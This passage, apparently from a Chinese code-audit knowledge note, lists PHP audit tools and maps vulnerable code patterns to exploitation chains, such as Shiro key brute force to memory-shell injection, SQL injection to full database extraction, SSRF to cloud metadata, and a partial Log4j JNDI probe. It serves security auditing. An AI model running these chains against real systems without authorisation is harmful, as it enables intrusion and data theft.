| **Amass** | 依赖分析 | 供应链+第三方组件漏洞匹配 |

### 6.5 PHP审计工具箱

| 工具 | 功能 |
|------|------|
| **RIPS** | PHP静态分析(已停维护，参考其规则库) |
| **PHPStan** | PHP静态类型分析+漏洞规则插件 |
| **Psalm** | 类型推断+污点分析 |
| **Phan** | AST分析+插件扩展 |
| **php-malware-finder** | 恶意PHP代码检测(混淆/加密/Webshell) |
| **PHP-Parser** | PHP AST解析器(自定义规则) |
| **webshell-detect** | WebShell检测(关键词/熵/混淆度) |
| **phpvuln** | 常见PHP漏洞扫描(SQLi/XSS/File Inclusion) |
| **joomscan** | Joomla CMS专用审计 |
| **wpscan** | Wordpress CMS专用审计 |
| **droopescan** | Drupal CMS专用审计 |

---

## 自动触发信号

| 发现信号 | 自动执行 |
|---------|---------|
| Java反序列化(@type/ObjectInputStream/Serializable) | 查[[java-deserialization-full-matrix]] → Fastjson/Shiro/Jackson对应链 → RCE |
| MyBatis `${}`/HQL拼接/原生SQL拼接 | SQL注入定位 → 注入点确认 → 全数据库提取 |
| RestTemplate/WebClient/OkHttp调用 | SSRF检测 → URL完全可控? → 内网IP绕过+云metadata |
| Runtime.exec/ProcessBuilder | 命令注入检测 → Shell拼接? → 参数列表形式? |
| DocumentBuilder/SAXParser/SAXReader | XXE检测 → DOCTYPE禁用? → External Entity禁用? |
| Actuator(/actuator/env/heapdump) | heapdump下载 → SpringBoot漏洞全链 |
| Fastjson/Jackson引用 | @type注入探测 → JdbcRowSetImpl+LDAP/TemplatesImpl |
| Shiro rememberMe | 22密钥爆破 → CB链 → 内存马注入 |
| Log4j2引用(2.0-2.17.0) | ${jndi:ldap://OOB外带 → 完整漏洞确认 |
| PHP: include/require + 用户输入 | LFI → php://filter读源码 → Session包含 → Log投毒 |
| PHP: unserialize/phar:// | 反序列化 → 原生gadget链 → POP链构造 → PHAR上传 |
| PHP: extract()/parse_str()/$$ | 变量覆盖 → 绕过认证 → 覆盖控制流程 |
| PHP: CMS(WordPress/Drupal/Joomla) | CMS专项审计 → CVE匹配+插件扫描 |
| Python: pickle.loads/joblib.load | 反序列化 → __reduce__ RCE |
| Python: render_template_string + 用户输入 | SSTI → Jinja2沙箱逃逸 → 越级提权 |
| Python: subprocess with shell=True | 命令注入检测 |
| Python: SQLAlchemy text()条件 | 参数化? → 动态拼接注入? |
| Python: Django Debug模式 | DEBUG=True → Debug Console PIN计算 → RCE |
| Node.js: __proto__/_.merge/assign | 原型污染 → 类RCE链(gadget匹配) |
| Node.js: exec/spawn shell=true | 命令注入 → SSJI(Server-Side JS注入) |
| Node.js: vm2/vm.Script | VM2沙箱逃逸 → CVSS 10.0 → 需isolated-vm |
| Node.js: axios/got/request + user URL | 连环CVE SSRF检测 |
| Go: text/template解析用户输入 | Go模板注入 → 任意函数调用 |
| Go: exec.Command("bash","-c","...") | Go命令注入 → 参数列表vs字符串 |
| Rust: u8/u16/i8 + 算术运算 | 整数溢出 → checked_add/saturating_add |
| Rust: unsafe块 | unsafe裸指针 → 内存安全漏洞 |
| C#: BinaryFormatter/LosFormatter | ViewState反序列化 → MAC密钥爆破 → RCE |
| .NET: TypeNameHandling | example.com RCE → TypeConfuseDelegate |
| CodeQL可用(已编译.ql数据库) | CodeQL精确查询 → 污点传播 + 数据流分析 |
| Semgrep可用(规则文件存在) | Semgrep快速规则检测 → CI/CD集成 |
| AI/LLM审计辅助 | SCCA多Agent → 交叉验证 → 行级漏洞定位 |

**Why:** 基于420+篇代码审计文章精华提炼，覆盖Java 9个子类(Fastjson/Jackson/Shiro/WebLogic/SpringBoot/MyBatis/RestTemplate/ProcessBuilder/Log4j2)+PHP 5个子类(SQLi/反序列化/LFI/变量覆盖/CMS)+Python 5个子类(pickle/SSTI/SQLAlchemy/subprocess/Django)+Node.js 5个子类(原型污染/命令注入/VM2沙箱/axios SSRF/npm)+Go/Rust/C#双维度+工具链CodeQL(87.8%) vs Semgrep(70.3%)精度对比+SAST/DAST/IAST/RASP全类+AI辅助(SCCA多智能体)。每类包含检测方法/Payload/绕过技巧/修复建议四要素，实战可立即应用。

**How to apply:** 收到代码审计任务→查本文"自动触发信号"表→按语言/框架定位(Java/PHP/Python/Node.js/Go-Rust-C#)→比对检测模式→执行对应Payload验证→精确报告。配合[[java-deserialization-full-matrix]]深度Java反序列化，配合[[js-reverse-engineering-enhanced]] JS加密逆向，配合[[vulnerability-chaining-master]]漏洞组合攻击链。
